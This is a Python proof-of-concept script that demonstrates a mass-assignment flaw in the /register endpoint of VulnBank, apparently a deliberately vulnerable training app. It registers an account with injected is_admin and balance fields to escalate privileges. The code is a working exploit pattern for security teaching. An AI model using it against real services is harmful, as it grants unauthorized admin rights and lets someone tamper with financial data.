#!/usr/bin/env python3
"""
Show mass assignment on VulnBank's /register endpoint.

The register handler takes the JSON you send and writes those fields straight
onto the new user row. It's supposed to accept only username + password, but it
also accepts is_admin and balance - so you can register yourself as an admin
with any balance you like.

This registers two accounts and reads each back so you can compare:
  - a normal account (just username + password)
  - an "injected" account that also sends is_admin:true and a big balance

Authorized use only: a sanctioned training target. Both accounts are ones you
create here; this does not touch anyone else's data.

Example:
    python3 mass_assign.py --base https://vulnbank.org
"""

import argparse
import json
import secrets
import urllib.request
import urllib.error


def post(base_url, path, payload, token=None):
    """POST a JSON payload (optionally authenticated). Return (status, body)."""
    url = base_url.rstrip("/") + path
    data = json.dumps(payload).encode()
    headers = {"Content-Type": "application/json", "User-Agent": "day06-mass-assign"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    request = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as error:
        body = error.read() or b"{}"
        try:
            return error.code, json.loads(body)
        except json.JSONDecodeError:
            return error.code, {}


def get(base_url, path, token):
    """GET an authenticated endpoint. Return (status, body)."""
    url = base_url.rstrip("/") + path
    request = urllib.request.Request(
        url, headers={"Authorization": f"Bearer {token}", "User-Agent": "day06-mass-assign"})
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, json.loads(response.read() or b"{}")
    except urllib.error.HTTPError as error:
        return error.code, {}


def register_and_read(base_url, username, password, extra_fields):
    """Register a user (with any extra fields), log in, and read the user back."""
    payload = {"username": username, "password": password}
    payload.update(extra_fields)

    status, body = post(base_url, "/register", payload)
    debug = body.get("debug_data", {})
    print(f"  register HTTP {status} | fields stored: {debug.get('fields_registered')}")

    user_id = debug.get("user_id")
    token = post(base_url, "/login", {"username": username, "password": password})[1].get("token")
    read_status, read_body = get(base_url, f"/api/v3/user/{user_id}", token)
    return read_body.get("user", {})


def main():
    parser = argparse.ArgumentParser(description="Mass-assignment PoC for VulnBank /register.")
    parser.add_argument("--base", required=True)
    args = parser.parse_args()

    suffix = secrets.token_hex(3)
    password = "Testpass123!"

    print("[1] normal registration (username + password only)")
    normal = register_and_read(args.base, f"normal_{suffix}", password, {})
    print(f"      -> is_admin={normal.get('is_admin')}  balance={normal.get('balance')}")

    print("\n[2] injected registration (also sends is_admin:true, balance:1000000)")
    injected = register_and_read(args.base, f"admin_{suffix}", password,
                                 {"is_admin": True, "balance": 1000000})
    print(f"      -> is_admin={injected.get('is_admin')}  balance={injected.get('balance')}")

    if injected.get("is_admin") is True:
        print("\nRESULT: VULNERABLE - mass assignment let a normal signup become admin")
    else:
        print("\nRESULT: injection did not stick")


if __name__ == "__main__":
    main()
